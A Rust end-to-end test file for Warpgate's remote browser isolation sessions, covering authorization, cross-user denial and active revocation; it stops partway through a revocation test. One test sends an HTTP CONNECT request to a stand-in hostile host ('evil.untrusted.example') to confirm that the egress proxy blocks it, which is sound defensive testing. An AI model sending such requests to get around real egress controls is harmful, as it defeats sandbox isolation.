#![cfg(target_os = "linux")]

use std::collections::{BTreeMap, HashMap};
use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex as StdMutex};
use std::time::{Duration, Instant};

use async_trait::async_trait;
use futures::{SinkExt, StreamExt};
use http::StatusCode;
use nix::unistd::getuid;
use poem::Server;
use poem::listener::{Acceptor, Listener, TcpListener};
use sea_orm::{ActiveModelTrait, ColumnTrait, EntityTrait, QueryFilter, Set};
use serde_json::{Value, json};
use tempfile::TempDir;
use time::OffsetDateTime;
use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};
use tokio::net::{UnixListener, UnixStream};
use tokio::sync::Mutex;
use tokio_tungstenite::tungstenite::Message as WsMessage;
use tokio_tungstenite::tungstenite::client::IntoClientRequest;
use tokio_util::sync::CancellationToken;
use tracing::field::{Field, Visit};
use tracing_subscriber::layer::{Context, SubscriberExt};
use tracing_subscriber::{Layer, Registry};
use uuid::Uuid;
use warpgate_common::helpers::hash::hash_secret;
use warpgate_common::{
    GlobalParams, RemoteBrowserClipboardMode, RemoteBrowserSessionLimits,
    RemoteBrowserTransferPolicy, RoleId, Secret, TargetId, TargetOptions,
    TargetRemoteBrowserOptions, Tls, UserId, UserSessionId, WarpgateConfig, WarpgateConfigStore,
};
use warpgate_core::Services;
use warpgate_db_entities::{
    ApiToken, Role, Target, TargetRoleAssignment, User, UserRoleAssignment,
};
use warpgate_protocol_http::HTTPProtocolServer;
use warpgate_rbi::{RbiClientManager, RbiManagerConfig};
use warpgate_rbi_broker::{
    BrokerClient, BrokerConfig, BrokerError, BrokerServerHandle, BrokerService, CgroupManager,
    ContainerRuntime, DEFAULT_GUEST_PROXY_ADDR, DEFAULT_SOCKET_MODE, GuestFsPaths,
    MockContainerRuntime, OrphanReapReason, PeerAuthPolicy, RuntimeSpawnSpec, RuntimeTaskInfo,
    SessionProfile, handle_single_shot_handshake_stream,
};

// ---------------------------------------------------------------------------
// Audit event capture layer for secret-free verification
// ---------------------------------------------------------------------------

#[derive(Clone, Default)]
struct CapturedAuditEvents {
    events: Arc<StdMutex<Vec<BTreeMap<String, String>>>>,
}

impl CapturedAuditEvents {
    fn snapshot(&self) -> Vec<BTreeMap<String, String>> {
        self.events.lock().unwrap().clone()
    }
}

struct FieldCollector(BTreeMap<String, String>);

impl Visit for FieldCollector {
    fn record_debug(&mut self, field: &Field, value: &dyn std::fmt::Debug) {
        self.0.insert(field.name().to_owned(), format!("{value:?}"));
    }

    fn record_str(&mut self, field: &Field, value: &str) {
        self.0.insert(field.name().to_owned(), value.to_owned());
    }

    fn record_u64(&mut self, field: &Field, value: u64) {
        self.0.insert(field.name().to_owned(), value.to_string());
    }

    fn record_i64(&mut self, field: &Field, value: i64) {
        self.0.insert(field.name().to_owned(), value.to_string());
    }

    fn record_bool(&mut self, field: &Field, value: bool) {
        self.0.insert(field.name().to_owned(), value.to_string());
    }
}

impl<S: tracing::Subscriber> Layer<S> for CapturedAuditEvents {
    fn on_event(&self, event: &tracing::Event<'_>, _ctx: Context<'_, S>) {
        if event.metadata().target() != "audit" {
            return;
        }
        let mut collector = FieldCollector(BTreeMap::new());
        event.record(&mut collector);
        if let Ok(mut guard) = self.events.lock() {
            guard.push(collector.0);
        }
    }
}

// ---------------------------------------------------------------------------
// Mock guest runtime backing real BrokerService + BrokerSandboxLauncher
// ---------------------------------------------------------------------------

struct MockGuestRuntime {
    inner: MockContainerRuntime,
    guest_fs_root: PathBuf,
    spawn_count: AtomicUsize,
    destroy_count: AtomicUsize,
    cancels: Mutex<HashMap<Uuid, CancellationToken>>,
    recorded_cdp_commands: Arc<StdMutex<Vec<Value>>>,
}

impl MockGuestRuntime {
    fn new(guest_fs_root: PathBuf) -> Self {
        Self {
            inner: MockContainerRuntime::new(),
            guest_fs_root,
            spawn_count: AtomicUsize::new(0),
            destroy_count: AtomicUsize::new(0),
            cancels: Mutex::new(HashMap::new()),
            recorded_cdp_commands: Arc::new(StdMutex::new(Vec::new())),
        }
    }

    fn spawn_count(&self) -> usize {
        self.spawn_count.load(Ordering::SeqCst)
    }

    fn destroy_count(&self) -> usize {
        self.destroy_count.load(Ordering::SeqCst)
    }

    fn insert_orphan_task(&self, session_id: Uuid) {
        self.inner.insert_orphan_task(session_id);
    }

    fn active_session_ids(&self) -> std::collections::HashSet<Uuid> {
        self.inner.active_session_ids()
    }

    fn destroyed_sessions(&self) -> Vec<Uuid> {
        self.inner.destroyed_sessions()
    }

    fn recorded_commands(&self) -> Vec<Value> {
        self.recorded_cdp_commands.lock().unwrap().clone()
    }
}

#[async_trait]
impl ContainerRuntime for MockGuestRuntime {
    async fn spawn(&self, spec: &RuntimeSpawnSpec) -> Result<RuntimeTaskInfo, BrokerError> {
        self.spawn_count.fetch_add(1, Ordering::SeqCst);
        let info = self.inner.spawn(spec).await?;

        if let Some(parent) = info.vsock_uds_path.parent()
            && !parent.as_os_str().is_empty()
        {
            std::fs::create_dir_all(parent)?;
        }
        let _ = std::fs::remove_file(&info.vsock_uds_path);
        let listener = UnixListener::bind(&info.vsock_uds_path)?;

        let cancel = CancellationToken::new();
        self.cancels
            .lock()
            .await
            .insert(spec.session_id, cancel.clone());

        let guest_paths = GuestFsPaths {
            policy_dir: self
                .guest_fs_root
                .join(spec.session_id.to_string())
                .join("managed"),
            ca_cert_path: self
                .guest_fs_root
                .join(spec.session_id.to_string())
                .join("ca.pem"),
        };
        let recorded = Arc::clone(&self.recorded_cdp_commands);

        tokio::spawn(async move {
            let accept_res = tokio::select! {
                () = cancel.cancelled() => return,
                res = listener.accept() => res,
            };
            drop(listener);

            let Ok((mut stream, _)) = accept_res else {
                return;
            };

            if handle_single_shot_handshake_stream(
                &mut stream,
                &guest_paths,
                DEFAULT_GUEST_PROXY_ADDR,
            )
            .await
            .is_err()
            {
                return;
            }

            // Now act as Chromium `--remote-debugging-pipe` over the SAME open control stream.
            let (read_half, mut write_half) = tokio::io::split(stream);
            let mut reader = BufReader::new(read_half);

            let attach_evt = json!({
                "method": "Target.attachedToTarget",
                "params": {
                    "sessionId": "page-sid-1",
                    "targetInfo": {
                        "targetId": "target-primary-1",
                        "type": "page",
                        "url": "about:blank"
                    }
                }
            })
            .to_string();
            if write_nul_json(&mut write_half, &attach_evt).await.is_err() {
                return;
            }

            let mut frame_seq = 1u64;
            loop {
                let mut buf = Vec::new();
                let read_res = tokio::select! {
                    () = cancel.cancelled() => break,
                    res = reader.read_until(0u8, &mut buf) => res,
                };
                match read_res {
                    Ok(0) | Err(_) => break,
                    Ok(_) => {
                        if buf.last() == Some(&0) {
                            buf.pop();
                        }
                        if let Ok(cmd) = serde_json::from_slice::<Value>(&buf) {
                            let method = cmd
                                .get("method")
                                .and_then(Value::as_str)
                                .unwrap_or_default()
                                .to_owned();
                            let id = cmd.get("id").and_then(Value::as_u64);
                            if let Ok(mut guard) = recorded.lock() {
                                guard.push(cmd);
                            }

                            if let Some(cmd_id) = id {
                                let ack = json!({ "id": cmd_id, "result": {} }).to_string();
                                if write_nul_json(&mut write_half, &ack).await.is_err() {
                                    break;
                                }
                            }

                            if method == "Page.startScreencast" {
                                let frame_evt = json!({
                                    "method": "Page.screencastFrame",
                                    "sessionId": "page-sid-1",
                                    "params": {
                                        "data": "/9j/4AAQSkZJRg==",
                                        "metadata": {
                                            "deviceWidth": 1280,
                                            "deviceHeight": 720,
                                            "timestamp": 1.0
                                        },
                                        "sessionId": frame_seq
                                    }
                                })
                                .to_string();
                                frame_seq = frame_seq.saturating_add(1);
                                if write_nul_json(&mut write_half, &frame_evt).await.is_err() {
                                    break;
                                }
                            }
                        }
                    }
                }
            }
        });

        Ok(info)
    }

    async fn destroy(&self, session_id: Uuid) -> Result<(), BrokerError> {
        self.destroy_count.fetch_add(1, Ordering::SeqCst);
        if let Some(cancel) = self.cancels.lock().await.remove(&session_id) {
            cancel.cancel();
        }
        self.inner.destroy(session_id).await
    }

    async fn list_tasks(&self) -> Result<Vec<Uuid>, BrokerError> {
        self.inner.list_tasks().await
    }
}

async fn write_nul_json<W: AsyncWriteExt + Unpin>(
    writer: &mut W,
    json_str: &str,
) -> std::io::Result<()> {
    writer.write_all(json_str.as_bytes()).await?;
    writer.write_all(&[0u8]).await?;
    writer.flush().await
}

// ---------------------------------------------------------------------------
// E2E Test Harness (real Services + SQLite + HTTP/WS server + BrokerService)
// ---------------------------------------------------------------------------

struct E2eHarness {
    _tmp: TempDir,
    addr: SocketAddr,
    services: Services,
    admin_token: String,
    broker_service: Arc<BrokerService>,
    broker_handle: Option<BrokerServerHandle>,
    broker_client: BrokerClient,
    cgroup: CgroupManager,
    runtime: Arc<MockGuestRuntime>,
    egress_dir: PathBuf,
    http_client: reqwest::Client,
    server_task: tokio::task::JoinHandle<()>,
}

impl E2eHarness {
    async fn start() -> Self {
        Self::start_with_lease_ttl(Duration::from_secs(600)).await
    }

    async fn start_with_lease_ttl(max_lease_ttl: Duration) -> Self {
        let tmp = tempfile::Builder::new()
            .prefix("rbi-")
            .tempdir_in("/tmp")
            .unwrap();
        let config_path = tmp.path().join("warpgate.yaml");
        let db_path = tmp.path().join("warpgate.sqlite");
        let admin_token = format!("admin-secret-token-{}", Uuid::new_v4());

        let mut config = WarpgateConfig {
            store: WarpgateConfigStore::default(),
        };
        config.store.database_url = Secret::new(format!("sqlite://{}?mode=rwc", db_path.display()));
        let params = GlobalParams::new(config_path, false).unwrap();
        let services = Services::new(config, Some(admin_token.clone()), params)
            .await
            .unwrap();

        let uid = getuid().as_raw();
        let cgroup = CgroupManager::new(tmp.path().join("cgroups/warpgate-rbi.slice"));
        let runtime = Arc::new(MockGuestRuntime::new(tmp.path().join("guest-fs")));
        let broker_sock = tmp.path().join("broker/broker.sock");
        let vsock_dir = tmp.path().join("vsock");
        let egress_dir = tmp.path().join("egress");

        let broker_cfg = BrokerConfig {
            socket_path: broker_sock.clone(),
            socket_mode: DEFAULT_SOCKET_MODE,
            peer_auth: PeerAuthPolicy::allow_uids(vec![uid]),
            vsock_dir,
            egress_dir: egress_dir.clone(),
            max_lease_ttl,
            heartbeat_ttl: Duration::from_secs(90),
            reconcile_interval: Duration::from_secs(60),
            max_sessions: 16,
            warm_pool_size: 0,
        };
        let broker_service = Arc::new(BrokerService::new(
            broker_cfg,
            cgroup.clone(),
            runtime.clone(),
        ));
        let broker_handle = broker_service.clone().start_background().await.unwrap();
        let broker_client = BrokerClient::new(broker_handle.socket_path());

        let rbi_manager = Arc::new(RbiClientManager::with_config(RbiManagerConfig {
            broker_socket_path: broker_sock,
            egress_socket_dir: egress_dir.clone(),
            profile: SessionProfile::Standard,
            ..RbiManagerConfig::default()
        }));

        let app = HTTPProtocolServer::build_app_with_rbi_manager(&services, rbi_manager).await;
        let acceptor = TcpListener::bind("127.0.0.1:0")
            .into_acceptor()
            .await
            .unwrap();
        let addr = *acceptor.local_addr()[0].as_socket_addr().unwrap();
        let server_task = tokio::spawn(async move {
            let _ = Server::new_with_acceptor(acceptor).run(app).await;
        });

        Self {
            _tmp: tmp,
            addr,
            services,
            admin_token,
            broker_service,
            broker_handle: Some(broker_handle),
            broker_client,
            cgroup,
            runtime,
            egress_dir,
            http_client: reqwest::Client::new(),
            server_task,
        }
    }

    fn base_url(&self) -> String {
        format!("http://{}", self.addr)
    }

    fn ws_url(&self, session_id: UserSessionId) -> String {
        format!(
            "ws://{}/@warpgate/api/web-rbi/sessions/{}/stream",
            self.addr, session_id.0
        )
    }

    async fn create_user_with_token(&self, username: &str) -> (UserId, String) {
        let user_id = UserId(Uuid::new_v4());
        User::ActiveModel {
            id: Set(user_id),
            username: Set(username.to_owned()),
            credential_policy: Set(json!({})),
            description: Set(String::new()),
            rate_limit_bytes_per_second: Set(None),
            ldap_server_id: Set(None),
            ldap_object_uuid: Set(None),
            allowed_ip_ranges: Set(json!([])),
            provider: Set(None),
        }
        .insert(&self.services.db)
        .await
        .unwrap();

        let token = format!("wg-user-token-{username}-{}", Uuid::new_v4());
        ApiToken::ActiveModel {
            id: Set(Uuid::new_v4()),
            user_id: Set(user_id),
            created: Set(OffsetDateTime::now_utc()),
            expiry: Set(OffsetDateTime::now_utc() + time::Duration::hours(24)),
            label: Set(format!("{username}-e2e-token")),
            secret_hash: Set(hash_secret(&token)),
        }
        .insert(&self.services.db)
        .await
        .unwrap();

        (user_id, token)
    }

    async fn create_role(&self, name: &str) -> RoleId {
        let role_id = RoleId(Uuid::new_v4());
        Role::ActiveModel {
            id: Set(role_id),
            name: Set(name.to_owned()),
            description: Set(String::new()),
            is_default: Set(false),
            provider: Set(None),
        }
        .insert(&self.services.db)
        .await
        .unwrap();
        role_id
    }

    async fn assign_user_role(&self, user_id: UserId, role_id: RoleId) {
        UserRoleAssignment::ActiveModel {
            user_id: Set(user_id),
            role_id: Set(role_id),
            granted_at: Set(Some(OffsetDateTime::now_utc())),
            expires_at: Set(None),
            revoked_at: Set(None),
        }
        .insert(&self.services.db)
        .await
        .unwrap();
    }

    async fn create_rbi_target(
        &self,
        name: &str,
        url: &str,
        transfer_policy: RemoteBrowserTransferPolicy,
    ) -> TargetId {
        let target_id = TargetId(Uuid::new_v4());
        let options = TargetOptions::RemoteBrowser(TargetRemoteBrowserOptions {
            url: url.to_owned(),
            allowed_origins: Vec::new(),
            allow_private_egress: false,
            tls: Tls::default(),
            transfer_policy,
            session_limits: RemoteBrowserSessionLimits::default(),
            egress_auth: Default::default(),
        });
        Target::ActiveModel {
            id: Set(target_id),
            name: Set(name.to_owned()),
            description: Set(String::new()),
            kind: Set(Target::TargetKind::RemoteBrowser),
            options: Set(serde_json::to_value(&options).unwrap()),
            rate_limit_bytes_per_second: Set(None),
            group_id: Set(None),
            ticket_max_duration_seconds: Set(None),
            ticket_requests_disabled: Set(false),
            ticket_require_approval: Set(false),
            ticket_max_uses: Set(None),
            require_approval: Set(false),
            provider: Set(None),
        }
        .insert(&self.services.db)
        .await
        .unwrap();
        target_id
    }

    async fn assign_target_role(&self, target_id: TargetId, role_id: RoleId) {
        TargetRoleAssignment::ActiveModel {
            target_id: Set(target_id),
            role_id: Set(role_id),
        }
        .insert(&self.services.db)
        .await
        .unwrap();
    }

    async fn post_create_session(&self, token: &str, target_id: TargetId) -> reqwest::Response {
        self.http_client
            .post(format!(
                "{}/@warpgate/api/web-rbi/sessions",
                self.base_url()
            ))
            .header("X-Warpgate-Token", token)
            .json(&json!({
                "target_id": target_id.0,
                "width": 1280,
                "height": 720,
            }))
            .send()
            .await
            .unwrap()
    }

    async fn create_session_ok(&self, token: &str, target_id: TargetId) -> UserSessionId {
        let resp = self.post_create_session(token, target_id).await;
        assert_eq!(resp.status(), StatusCode::CREATED);
        let body: Value = resp.json().await.unwrap();
        let id = body["session_id"].as_str().unwrap();
        UserSessionId(Uuid::parse_str(id).unwrap())
    }

    async fn connect_ws(
        &self,
        token: &str,
        session_id: UserSessionId,
    ) -> Result<
        tokio_tungstenite::WebSocketStream<
            tokio_tungstenite::MaybeTlsStream<tokio::net::TcpStream>,
        >,
        tokio_tungstenite::tungstenite::Error,
    > {
        let mut req = self.ws_url(session_id).into_client_request().unwrap();
        req.headers_mut()
            .insert("X-Warpgate-Token", token.parse().unwrap());
        let (ws, _) = tokio_tungstenite::connect_async(req).await?;
        Ok(ws)
    }

    async fn wait_for_broker_empty(&self) {
        let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
        loop {
            let sessions = self.broker_client.list_sessions().await.unwrap();
            let active_rt = self.runtime.active_session_ids();
            let active_cg = self.cgroup.list_session_cgroups().unwrap();
            if sessions.is_empty() && active_rt.is_empty() && active_cg.is_empty() {
                return;
            }
            assert!(
                tokio::time::Instant::now() < deadline,
                "broker session was not destroyed cleanly: sessions={sessions:?}, rt={active_rt:?}, cg={active_cg:?}"
            );
            tokio::time::sleep(Duration::from_millis(25)).await;
        }
    }

    async fn shutdown(mut self) {
        self.server_task.abort();
        if let Some(handle) = self.broker_handle.take() {
            handle.shutdown().await;
        }
    }
}

async fn recv_until_connected_and_frame(
    ws: &mut tokio_tungstenite::WebSocketStream<
        tokio_tungstenite::MaybeTlsStream<tokio::net::TcpStream>,
    >,
) -> Vec<Value> {
    let mut received = Vec::new();
    let mut saw_connected = false;
    let mut saw_frame = false;
    let deadline = tokio::time::Instant::now() + Duration::from_secs(5);

    while !(saw_connected && saw_frame) {
        let remaining = deadline.saturating_duration_since(tokio::time::Instant::now());
        assert!(
            !remaining.is_zero(),
            "timed out waiting for connected+frame; received so far: {received:?}"
        );
        let next = tokio::time::timeout(remaining, ws.next())
            .await
            .expect("WS recv timed out")
            .expect("WS stream ended before connected+frame")
            .expect("WS frame error");
        match next {
            WsMessage::Text(text) => {
                let val: Value = serde_json::from_str(text.as_str()).unwrap();
                if val.get("type") == Some(&json!("phase"))
                    && val.get("phase") == Some(&json!("connected"))
                {
                    saw_connected = true;
                }
                if val.get("type") == Some(&json!("frame")) {
                    saw_frame = true;
                }
                received.push(val);
            }
            WsMessage::Binary(bytes) => {
                assert!(
                    bytes.len() >= 18,
                    "binary WRBI frame must be at least 18 bytes, got {}",
                    bytes.len()
                );
                assert_eq!(&bytes[0..4], b"WRBI");
                assert_eq!(bytes[4], 1);
                let format_byte = bytes[5];
                let format = match format_byte {
                    0 => "jpeg",
                    1 => "webp",
                    other => panic!("unexpected WRBI frame format byte: {other}"),
                };
                let width = u16::from_be_bytes([bytes[6], bytes[7]]);
                let height = u16::from_be_bytes([bytes[8], bytes[9]]);
                let seq = u64::from_be_bytes([
                    bytes[10], bytes[11], bytes[12], bytes[13], bytes[14], bytes[15], bytes[16],
                    bytes[17],
                ]);
                let payload: Vec<u8> = bytes[18..].to_vec();
                saw_frame = true;
                received.push(json!({
                    "type": "binary_frame",
                    "format": format,
                    "format_byte": format_byte,
                    "width": width,
                    "height": height,
                    "seq": seq,
                    "payload": payload,
                }));
            }
            _ => {}
        }
    }

    received
}

async fn wait_for_ws_close_immediately(
    ws: &mut tokio_tungstenite::WebSocketStream<
        tokio_tungstenite::MaybeTlsStream<tokio::net::TcpStream>,
    >,
    max_wait: Duration,
) -> Duration {
    let started = Instant::now();
    let deadline = tokio::time::Instant::now() + max_wait;
    loop {
        let remaining = deadline.saturating_duration_since(tokio::time::Instant::now());
        assert!(
            !remaining.is_zero(),
            "active WebSocket did not close promptly within {max_wait:?}"
        );
        match tokio::time::timeout(remaining, ws.next()).await {
            Ok(Some(Ok(WsMessage::Close(_))) | None) => return started.elapsed(),
            Ok(Some(Err(_))) => return started.elapsed(),
            Ok(Some(Ok(_))) => {
                // Drain trailing structural messages (e.g. `phase: closed`) until EOF/Close.
            }
            Err(_) => {
                panic!("active WebSocket did not close promptly within {max_wait:?}");
            }
        }
    }
}

// ---------------------------------------------------------------------------
// 1. Authorized session lifecycle + unauthorized denial without broker call
// ---------------------------------------------------------------------------

#[tokio::test]
async fn authorized_user_creates_and_streams_while_unauthorized_user_is_denied_without_broker() {
    let harness = E2eHarness::start().await;

    let (alice_id, alice_token) = harness.create_user_with_token("alice").await;
    let (_bob_id, bob_token) = harness.create_user_with_token("bob").await;
    let role_id = harness.create_role("rbi-users").await;
    harness.assign_user_role(alice_id, role_id).await;

    let target_id = harness
        .create_rbi_target(
            "corp-portal",
            "https://portal.corp.example/app",
            RemoteBrowserTransferPolicy::default(),
        )
        .await;
    harness.assign_target_role(target_id, role_id).await;

    // 1. Unauthorized user Bob is denied with 403 WITHOUT ever invoking the broker!
    let denied_resp = harness.post_create_session(&bob_token, target_id).await;
    assert_eq!(denied_resp.status(), StatusCode::FORBIDDEN);
    assert_eq!(
        harness.runtime.spawn_count(),
        0,
        "unauthorized request must never invoke broker spawn"
    );
    assert!(
        harness
            .broker_client
            .list_sessions()
            .await
            .unwrap()
            .is_empty()
    );

    // 2. Authorized user Alice creates a session -> 201 Created.
    let session_id = harness.create_session_ok(&alice_token, target_id).await;

    // 3. GET /api/web-rbi/sessions lists the session for Alice, empty for Bob.
    let list_alice: Vec<Value> = harness
        .http_client
        .get(format!(
            "{}/@warpgate/api/web-rbi/sessions",
            harness.base_url()
        ))
        .header("X-Warpgate-Token", &alice_token)
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(list_alice.len(), 1);
    assert_eq!(list_alice[0]["session_id"], session_id.0.to_string());
    assert_eq!(list_alice[0]["target_name"], "corp-portal");

    let list_bob: Vec<Value> = harness
        .http_client
        .get(format!(
            "{}/@warpgate/api/web-rbi/sessions",
            harness.base_url()
        ))
        .header("X-Warpgate-Token", &bob_token)
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert!(list_bob.is_empty());

    // 4. GET /api/web-rbi/sessions/:session_id returns target metadata.
    let detail_resp = harness
        .http_client
        .get(format!(
            "{}/@warpgate/api/web-rbi/sessions/{}",
            harness.base_url(),
            session_id.0
        ))
        .header("X-Warpgate-Token", &alice_token)
        .send()
        .await
        .unwrap();
    assert_eq!(detail_resp.status(), StatusCode::OK);
    let detail: Value = detail_resp.json().await.unwrap();
    assert_eq!(detail["target_name"], "corp-portal");

    // 5. Connect over WS and verify phase=connected + streamed binary JPEG frame + mouse input forwarding.
    let mut ws = harness.connect_ws(&alice_token, session_id).await.unwrap();
    let msgs = recv_until_connected_and_frame(&mut ws).await;
    assert!(msgs.iter().any(|m| m["type"] == "resize_ack"));
    assert!(msgs.iter().any(|m| {
        m["type"] == "binary_frame"
            && m["format"] == "jpeg"
            && m["format_byte"] == 0
            && m["width"] == 1280
            && m["height"] == 720
            && m["payload"] == json!([0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10, b'J', b'F', b'I', b'F'])
    }));

    // Verify broker session, cgroup, and per-session EgressProxy UDS are live.
    assert_eq!(
        harness.broker_client.list_sessions().await.unwrap().len(),
        1
    );
    assert!(harness.cgroup.session_path(session_id.0).is_dir());
    let egress_sock = harness
        .egress_dir
        .join(format!("rbi-egress-{}.sock", session_id.0));
    assert!(
        egress_sock.exists(),
        "per-session EgressProxy UDS must exist"
    );

    // Exercise the live per-session EgressProxy UDS: disallowed origin must be rejected with 403.
    let mut egress_stream = UnixStream::connect(&egress_sock).await.unwrap();
    egress_stream
        .write_all(b"CONNECT evil.untrusted.example:443 HTTP/1.1\r\nHost: evil.untrusted.example:443\r\n\r\n")
        .await
        .unwrap();
    let mut egress_resp = vec![0u8; 256];
    let n = egress_stream.read(&mut egress_resp).await.unwrap();
    let resp_str = String::from_utf8_lossy(&egress_resp[..n]);
    assert!(
        resp_str.starts_with("HTTP/1.1 403"),
        "expected EgressProxy 403 for disallowed origin, got: {resp_str:?}"
    );

    // Send mouse input over WS and verify the mock guest receives Input.dispatchMouseEvent via CDP.
    ws.send(WsMessage::Text(
        json!({"type": "mouse_move", "x": 120.0, "y": 240.0})
            .to_string()
            .into(),
    ))
    .await
    .unwrap();
    let deadline = tokio::time::Instant::now() + Duration::from_secs(2);
    loop {
        if harness
            .runtime
            .recorded_commands()
            .iter()
            .any(|c| c.get("method") == Some(&json!("Input.dispatchMouseEvent")))
        {
            break;
        }
        assert!(
            tokio::time::Instant::now() < deadline,
            "mouse input was not forwarded to guest CDP pipe"
        );
        tokio::time::sleep(Duration::from_millis(20)).await;
    }

    // 6. User DELETE closes WS promptly and destroys broker session + cgroup.
    let del_resp = harness
        .http_client
        .delete(format!(
            "{}/@warpgate/api/web-rbi/sessions/{}",
            harness.base_url(),
            session_id.0
        ))
        .header("X-Warpgate-Token", &alice_token)
        .send()
        .await
        .unwrap();
    assert_eq!(del_resp.status(), StatusCode::NO_CONTENT);

    let close_elapsed = wait_for_ws_close_immediately(&mut ws, Duration::from_secs(3)).await;
    assert!(close_elapsed < Duration::from_secs(3));
    harness.wait_for_broker_empty().await;

    harness.shutdown().await;
}

// ---------------------------------------------------------------------------
// 2. Cross-user denial (User B denied on User A GET/DELETE/WS stream)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn cross_user_denial_blocks_get_delete_and_ws_stream() {
    let harness = E2eHarness::start().await;

    let (alice_id, alice_token) = harness.create_user_with_token("alice").await;
    let (bob_id, bob_token) = harness.create_user_with_token("bob").await;
    let role_id = harness.create_role("shared-rbi-role").await;
    // Even when BOTH users have role access to the same target, sessions are strictly user-owned.
    harness.assign_user_role(alice_id, role_id).await;
    harness.assign_user_role(bob_id, role_id).await;

    let target_id = harness
        .create_rbi_target(
            "shared-portal",
            "https://portal.corp.example/",
            RemoteBrowserTransferPolicy::default(),
        )
        .await;
    harness.assign_target_role(target_id, role_id).await;

    let alice_session = harness.create_session_ok(&alice_token, target_id).await;
    let mut alice_ws = harness
        .connect_ws(&alice_token, alice_session)
        .await
        .unwrap();
    let _ = recv_until_connected_and_frame(&mut alice_ws).await;

    // User B GET -> 404 (or 403).
    let bob_get = harness
        .http_client
        .get(format!(
            "{}/@warpgate/api/web-rbi/sessions/{}",
            harness.base_url(),
            alice_session.0
        ))
        .header("X-Warpgate-Token", &bob_token)
        .send()
        .await
        .unwrap();
    assert!(
        matches!(
            bob_get.status(),
            StatusCode::FORBIDDEN | StatusCode::NOT_FOUND
        ),
        "expected 403/404 for cross-user GET, got {}",
        bob_get.status()
    );

    // User B DELETE -> 404 (or 403) and MUST NOT affect Alice's session.
    let bob_del = harness
        .http_client
        .delete(format!(
            "{}/@warpgate/api/web-rbi/sessions/{}",
            harness.base_url(),
            alice_session.0
        ))
        .header("X-Warpgate-Token", &bob_token)
        .send()
        .await
        .unwrap();
    assert!(
        matches!(
            bob_del.status(),
            StatusCode::FORBIDDEN | StatusCode::NOT_FOUND
        ),
        "expected 403/404 for cross-user DELETE, got {}",
        bob_del.status()
    );

    // User B WS stream -> rejected with HTTP 403/404.
    let bob_ws_err = harness
        .connect_ws(&bob_token, alice_session)
        .await
        .expect_err("User B must not be able to connect to User A's WebSocket stream");
    match bob_ws_err {
        tokio_tungstenite::tungstenite::Error::Http(resp) => {
            assert!(
                matches!(resp.status(), StatusCode::FORBIDDEN | StatusCode::NOT_FOUND),
                "expected 403/404 for cross-user WS, got {}",
                resp.status()
            );
        }
        other => panic!("expected HTTP 403/404 WS handshake rejection, got: {other:?}"),
    }

    // Verify Alice's session and broker sandbox remain completely intact!
    assert_eq!(
        harness.broker_client.list_sessions().await.unwrap().len(),
        1
    );
    assert_eq!(harness.runtime.destroy_count(), 0);

    // Clean up Alice's session.
    let alice_del = harness
        .http_client
        .delete(format!(
            "{}/@warpgate/api/web-rbi/sessions/{}",
            harness.base_url(),
            alice_session.0
        ))
        .header("X-Warpgate-Token", &alice_token)
        .send()
        .await
        .unwrap();
    assert_eq!(alice_del.status(), StatusCode::NO_CONTENT);
    wait_for_ws_close_immediately(&mut alice_ws, Duration::from_secs(3)).await;
    harness.wait_for_broker_empty().await;

    harness.shutdown().await;
}

// ---------------------------------------------------------------------------
// 3. Active Revocation #1: Role revocation (`close_sessions_without_role_access`)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn active_revocation_role_revocation_closes_ws_immediately_and_destroys_broker_session() {
    let harness = E2eHarness::start().await;

    let (alice_id, alice_token) = harness.create_user_with_token("alice").await;
    let role_id = harness.create_role("rbi-access").await;
    harness.assign_user_role(alice_id, role_id).await;

    let target_id = harness
        .create_rbi_target(
            "finance-app",
            "https://finance.corp.example/",
            RemoteBrowserTransferPolicy::default(),
        )
        .await;
    harness.assign_target_role(target_id, role_id).await;

    let session_id = harness.create_session_ok(&alice_token, target_id).await;
    let mut ws = harness.connect_ws(&alice_token, session_id).await.unwrap();
    let _ = recv_until_connected_and_frame(&mut ws).await;
    assert_eq!(
        harness.broker_client.list_sessions().await.unwrap().len(),
        1
    );

    // Revoke Alice's role assignment and trigger `close_sessions_without_role_access`.
    UserRoleAssignment::Entity::delete_many()
        .filter(UserRoleAssignment::Column::UserId.eq(alice_id))
        .filter(UserRoleAssignment::Column::RoleId.eq(role_id))
        .exec(&harness.services.db)
        .await
        .unwrap();

    let revoke_start = Instant::now();
    harness
        .services
        .close_sessions_without_role_access()
        .await
        .unwrap();

    // Must close IMMEDIATELY (well under 60s DISCONNECT_GRACE).
    wait_for_ws_close_immediately(&mut ws, Duration::from_secs(3)).await;
    assert!(
        revoke_start.elapsed() < Duration::from_secs(5),
        "role revocation must bypass 60s DISCONNECT_GRACE"
    );

    harness.wait_for_broker_empty().await;
    assert!(harness.runtime.destroyed_sessions().contains(&session_id.0));

    // Subsequent GET must report 404.
    let after_get = harness
        .http_client
        .get(format!(
            "{}/@warpgate/api/web-rbi/sessions/{}",
            harness.base_url(),
            session_id.0
        ))
        .header("X-Warpgate-Token", &alice_token)
        .send()
        .await
        .unwrap();
    assert_eq!(after_get.status(), StatusCode::NOT_FOUND);

    harness.shutdown().await;
}

// ---------------------------------------------------------------------------
// 4. Active Revocation #2: Live target-policy edit (`PUT /admin/api/targets/:id`)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn active_revocation_live_target_policy_edit_closes_ws_immediately_and_destroys_broker_session()
 {
    let harness = E2eHarness::start().await;

    let (alice_id, alice_token) = harness.create_user_with_token("alice").await;
    let role_id = harness.create_role("rbi-access").await;
    harness.assign_user_role(alice_id, role_id).await;

    let target_id = harness
        .create_rbi_target(
            "hr-portal",
            "https://hr.corp.example/",
            RemoteBrowserTransferPolicy {
                clipboard: RemoteBrowserClipboardMode::Bidirectional,
                upload: true,
                download: true,
                print: true,
                ..Default::default()
            },
        )
        .await;
    harness.assign_target_role(target_id, role_id).await;

    let session_id = harness.create_session_ok(&alice_token, target_id).await;
    let mut ws = harness.connect_ws(&alice_token, session_id).await.unwrap();
    let _ = recv_until_connected_and_frame(&mut ws).await;
    assert_eq!(
        harness.broker_client.list_sessions().await.unwrap().len(),
